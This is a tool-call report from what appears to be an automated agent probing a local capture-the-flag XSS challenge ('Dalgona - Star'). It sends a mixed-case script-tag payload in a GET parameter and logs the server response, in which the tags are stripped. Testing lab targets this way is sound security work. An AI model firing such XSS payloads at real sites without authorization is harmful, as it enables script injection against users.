# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: test_nested_tag_xss_vectors
- **Call ID**: 3EL5Hb3KT8XYwCfzNf9NyRSQsay

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: XSS
method: GET
query-params: name=<ScRiPt>alert('XSS')</ScRiPt>
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32787/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32787/page)
[info] request packet (227 bytes):
GET /page?name=%3CScRiPt%3Ealert%28%27XSS%27%29%3C%2FScRiPt%3E HTTP/1.1
Host: 127.0.0.1:32787
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32787 is open
[info] dns: 275ns, connect: 186.635µs, server: 156.410558ms, total: 157.549188ms
[info] response: HTTP/1.0 200 OK (body size: 920)
[info] request packet [size:227] saved to /home/djx/yakit-projects/temp/http-request-2151153078.txt
[info] response packet [size:1075] saved to /home/djx/yakit-projects/temp/http-response-1118022710.txt
[info] response packet (1075 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 05:08:43 GMT
Content-Length: 920


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    alert('XSS')
                </form>
            </div>
        </div>
    </html>

[info] searching keyword pattern: XSS
[info] keyword match:
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  23 |                     <input type=text name=name placeholder="Enter your name...">
  24 >                     alert('XSS')
                                   ^~~~
  25 |                 </form>
  26 |             </div>
  27 |         </div>

``````````

## STDERR

(empty)
